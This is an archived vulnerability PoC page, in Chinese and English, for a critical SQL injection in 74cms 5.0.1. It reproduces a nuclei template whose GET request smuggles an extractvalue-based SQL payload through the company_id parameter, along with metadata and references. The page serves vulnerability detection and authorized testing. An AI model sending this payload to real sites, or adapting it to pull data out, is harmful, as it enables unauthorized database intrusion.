---
title: '74cms-sqli: 74cms Sql Injection'
cve: ''
severity: 高危
type: ''
vendor: ''
product: 74 cms
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/74cms-sqli.yaml
biupoc_url: https://poc.biu.life/ti/1bA413cx2mZpGFxvrMaXuQZBBs09kvUx4UNRRN0MMiM0E26F_jAA3Wj73NUG8Ux-UwqO2Q
references:
- https://github.com/Arvinthksrct/alltemplate/blob/main/74cms-sqli.yaml
- https://beaglesecurity.com/blog/vulnerability/74cms-sql-injection.html
- https://pentest-tools.com/vulnerabilities-exploits/74cms-ajax-commonphp-sql-injection_2582
- https://raw.githubusercontent.com/projectdiscovery/nuclei-templates/main/http/cves/2020/CVE-2020-22209.yaml
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cves/2020/CVE-2020-22208.yaml
- https://intel.enki-guard.com/vulnerability/CVE-2020-22212-74cms-sql-injection
- https://app.opencve.io/cve/?vendor=74cms
- https://nvd.nist.gov/vuln/detail/CVE-2020-22209
- https://github.com/SumedhDawadi/Custom-Nuclei-Template/blob/master/74cms-sqli.yaml
- https://vulners.com/cnvd/CNVD-2022-43224
---

# 74cms-sqli: 74cms Sql Injection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/1bA413cx2mZpGFxvrMaXuQZBBs09kvUx4UNRRN0MMiM0E26F_jAA3Wj73NUG8Ux-UwqO2Q) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：74 cms
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

A SQL injection vulnerability exists in 74cms 5.0.1 AjaxPersonalController.class.php.

## PoC

```yaml
id: 74cms-sqli

info:
  name: 74cms Sql Injection
  author: princechaddha
  severity: critical
  description: A SQL injection vulnerability exists in 74cms 5.0.1 AjaxPersonalController.class.php.
  reference:
    - https://github.com/possib1e/vuln/issues/3
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H
    cvss-score: 9.8
    cwe-id: CWE-89
  metadata:
    max-request: 1
  tags: 74cms,sqli,vuln
variables:
  num: "999999999"

http:
  - method: GET
    path:
      - '{{BaseURL}}/index.php?m=&c=AjaxPersonal&a=company_focus&company_id[0]=match&company_id[1][0]=test") and extractvalue(1,concat(0x7e,md5({{num}}))) -- a'

    matchers:
      - type: word
        words:
          - '{{md5({{num}})}}'
        part: body
# digest: 4a0a0047304502203d6477cb517851f199829e0a4b6cb291fdc460146149da3a4ba0d72fd0ee514e022100a75cd2a8a64118960e07e3a96a9932aa8bcdd4b3f9b1fdc1ab37ab1383b021ab:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_74cms-sqli-74cms-sql-injection.yaml`](../../pocs/2025/2025_74cms-sqli-74cms-sql-injection.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/74cms-sqli.yaml
- https://github.com/Arvinthksrct/alltemplate/blob/main/74cms-sqli.yaml
- https://beaglesecurity.com/blog/vulnerability/74cms-sql-injection.html
- https://pentest-tools.com/vulnerabilities-exploits/74cms-ajax-commonphp-sql-injection_2582
- https://raw.githubusercontent.com/projectdiscovery/nuclei-templates/main/http/cves/2020/CVE-2020-22209.yaml
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cves/2020/CVE-2020-22208.yaml
- https://intel.enki-guard.com/vulnerability/CVE-2020-22212-74cms-sql-injection
- https://app.opencve.io/cve/?vendor=74cms
- https://nvd.nist.gov/vuln/detail/CVE-2020-22209
- https://github.com/SumedhDawadi/Custom-Nuclei-Template/blob/master/74cms-sqli.yaml
- https://vulners.com/cnvd/CNVD-2022-43224
